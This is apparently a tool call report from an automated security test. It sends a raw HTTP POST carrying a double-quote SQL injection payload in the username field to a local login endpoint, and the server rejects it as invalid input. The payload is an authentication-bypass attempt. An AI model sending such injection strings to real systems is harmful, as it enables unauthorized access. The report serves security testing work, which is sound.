# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: test_double_quote_sqli
- **Call ID**: 3JTmZ8gbseUFSJS2Uhrv66zEltM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    username=emp"+oR+"1"="1&password=x&role=employee
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:5003/login (https=false)
[info] request packet (188 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0
Content-Length: 48

username=emp"+oR+"1"="1&password=x&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 125ns, connect: 110.91µs, server: 3.790581ms, total: 14.785588ms
[info] response: HTTP/1.1 200 OK (body size: 71)
[info] request packet [size:188] saved to /home/djx/yakit-projects/temp/http-request-610869544.txt
[info] response packet [size:236] saved to /home/djx/yakit-projects/temp/http-response-3407314218.txt
[info] response packet (236 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:04:45 GMT
Content-Type: application/json
Connection: close
Content-Length: 71

{
  "message": "Invalid input",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
